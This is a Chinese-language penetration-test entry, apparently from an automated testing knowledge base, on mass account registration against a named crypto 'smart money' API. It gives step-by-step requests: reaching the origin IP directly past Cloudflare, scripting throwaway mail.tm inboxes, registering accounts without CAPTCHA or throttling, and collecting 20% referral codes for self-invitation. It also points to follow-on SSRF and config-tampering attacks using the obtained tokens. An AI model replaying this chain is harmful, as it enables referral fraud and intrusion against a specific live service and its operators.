# smart-money-api 注册面零防自动化（可批量起号）+ 新号即得 20% 返佣资格

> 资产：`https://api-smartmoney.yjtech.xyz`（源站 `38.255.16.197:443`，证书 CN=api-smartmoney.yjtech.xyz，前端 `https://smartmoney.yjtech.xyz`，Cloudflare 在前）
> 归类：auth-validate control（注册链缺失人机校验与节流）｜严重度：medium
> 已验证：task#220 / finding_id=3131，verdict=verified / status=confirmed

## 0. 一句话

注册链 `POST /api/v1/auth/email-verification-code` + `POST /api/v1/auth/register` **只认邮箱验证码**：无图形码/CAPTCHA、无按 IP 或按账号的注册节流、无注册间隔限制。任何能自动收信的邮箱都可脚本化起号；每个新号即时获得独立邀请码 + 20% 返佣 + 100 USDC 起提 + 提现开关已开。

本条目同时是本目标其余低权越权条目的**取号前置**（settings 越权 / SSRF / 代币与队列读取均需要一个自助注册的 role=user JWT）。

## 1. 前置条件

- 一个可自动收信的一次性邮箱。实测 `mail.tm` 公共域 `fldubai.com` 可直接收码（发件人 `mcodes@163.com`，标题含 "Smart Money Monitor verification code"）。
- 目标 443 可直连。**必须 `--noproxy '*'`**（走平台/企业代理会改写响应形态，是本类目标最常见的假阴性）；直连源站建议 `--resolve api-smartmoney.yjtech.xyz:443:<源站IP> -k`。
- 串行、间隔 ≥1s。发码是真实外发，别做并发压测。

## 2. 零凭据先拿契约与限速基线（可选但强烈建议）

```
curl --noproxy '*' --resolve api-smartmoney.yjtech.xyz:443:<源站IP> -k -sS \
  https://api-smartmoney.yjtech.xyz/api/docs-json
# → 200 / ~13954B / paths=73；components.securitySchemes={bearer:{type:http,scheme:bearer,bearerFormat:JWT}}
# → 响应头 Ratelimit-Limit: 120
```

`/api/v1/health` → 200：postgres healthy / redis healthy / queues degraded("65 failed jobs need recovery") / telegram healthy("Bot token is valid")。

> 这两个面的完整判据见交叉引用条目，本条不重复展开。

## 3. 起号闭环（每账号 4 步）

### 3.1 建一次性邮箱

```
POST https://api.mail.tm/accounts
Content-Type: application/json

{"address":"smk<rand>@fldubai.com","password":"<REDACTED>"}
→ 201
```

### 3.2 发码（第一个判据点）

```
POST /api/v1/auth/email-verification-code HTTP/2
Host: api-smartmoney.yjtech.xyz
Content-Type: application/json
Origin: https://smartmoney.yjtech.xyz

{"email":"smk<rand>@fldubai.com"}

→ 201 {"success":true,"message":"Verification code sent","data":{"expiresIn":600}}
```

判据：响应体里**没有任何 captcha / challenge / token 字段**，即无需人机校验即可触发真实外发。

### 3.3 取码

`GET https://api.mail.tm/messages`（Bearer mail.tm token）→ 取该封邮件正文的 6 位码，如 `517857`，有效期 600s。

### 3.4 注册（第二个判据点）

```
POST /api/v1/auth/register HTTP/2
Host: api-smartmoney.yjtech.xyz
Content-Type: application/json
Origin: https://smartmoney.yjtech.xyz

{"email":"smk<rand>@fldubai.com","password":"<REDACTED>","verificationCode":"517857"}

→ 201
{"success":true,"message":"User registered","data":{
  "accessToken":"<JWT>",
  "user":{"id":"<uuid>","role":"user","isAdmin":false,"permissions":[]}}}
```

拿到 JWT 即完成取号；响应体自带 token，无需再走登录。

### 3.5 无限速自证（第三个判据点）

同出口 IP、数十秒后换新邮箱串行第二次，`register` 仍 **201**，全程无 `429`、无 CAPTCHA。本记录为 **2/2**。

> 口径：2 发样本只能断言"不存在秒级/分钟级按 IP 注册节流"，不足以断言绝对无限。要更强的结论就再加几发（注意发码是真实外发，保持 ≥1s 串行）。

## 4. 起号即得返佣资格（第四个判据点）

```
GET /api/v1/referrals HTTP/2
Host: api-smartmoney.yjtech.xyz
Authorization: Bearer <新注册 role=user JWT>

→ 200
{"invitationCode":"MEQQLXTZ",
 "invitationLinkPath":"/login?mode=register&ref=MEQQLXTZ",
 "currency":"USDC",
 "commissionRateBps":2000,
 "minimumWithdrawalAtomic":"100000000",
 "availableAtomic":"0","pendingAtomic":"0","totalEarnedAtomic":"0",
 "withdrawalsEnabled":true,
 "binding":null}
```

判读：`commissionRateBps=2000`（20%）、`minimumWithdrawalAtomic=100000000`（USDC 6 位精度 → 100 USDC）、`withdrawalsEnabled=true`、`invitationCode` 自动生成非空。每个新号都有独立邀请码，可自邀铺量。

## 5. 危害边界（同步实测，别外推）

这几条是同一轮里打出来的**负面证据**，复用者不要把它们当成遗漏：

| 动作 | 结果 | 含义 |
|---|---|---|
| `POST /api/v1/subscriptions/orders {"planCode":"pro_monthly","assetSymbol":"USDC"}` | 201 `status=pending`、`amountAtomic=29000000`、`payTo=<站方 Solana 收款地址>` | 能真实出单 |
| `POST /api/v1/subscriptions/orders/{id}/checkout` | 402 `{"status":"payment-required"}` | **无"自证已付"/回调伪造面**，必须真实链上转账 |
| `POST /api/v1/referrals/withdrawals` 金额 0 / 1 / 负数 / 超余额 / 刚好 100 USDC | 全 400（"invalid" / "must be at least 100 USDC" / "Insufficient available commission"） | 业务规则完整 |
| `GET /api/v1/referrals/withdrawals` | 200 `[]` | 未落任何脏单 |
| 跨账号读 A 的订单（持 B 的 JWT） | 404 `Subscription order not found` | 订单 IDOR 判阴 |
| 9 个 admin 端点（users/permissions/subscription/plans/referrals settings/withdrawals/feedback/audit-logs/role） | 全 403 | 管理面守卫齐全 |

→ 因此本条成立的是"**注册面零防自动化 + 返佣资格可批量获得**"，**不含**直接提现、伪造到账或管理面越权。

## 6. 常见失败原因

- 走了平台/企业代理 → TLS/响应体被改写，形似"接口不存在"。一律 `--noproxy '*'`。
- 裸打源站 IP 不带 `--resolve`/SNI → 证书 CN 不匹配，TLS 失败。用 `--resolve <域名>:443:<IP> -k`。
- 邮箱域被目标侧黑名单 → 发码 201 但收不到信；换用 `fldubai.com` 之类实测可收的公共域。
- 拿旧验证码重放 → 600s 过期，必须现取。
- 把"注册成功"当"可提现" → 可用余额 `availableAtomic=0` 时任何提现都 400，需真实产生返佣。

## 7. 交叉引用

- `/api/docs-json` 零凭据泄露 73 条接口全清单 + `/api/v1/health` 组件拓扑：见 kb 条目 `smart-money-api-nestjs-health-docs-unauth-component-topology`。
- 用本链取到的 role=user JWT 可直接打穿的后续面：`smart-money-api-settings-bac-lowpriv-jwt-patch-global-config`（PATCH 全局配置）、`smart-money-api-settings-rpc-ssrf-lowpriv-jwt-oob`（SSRF）、`smart-money-api-tokens-queues-failed-lowpriv-mass-read`（全量代币库 + 失败队列）。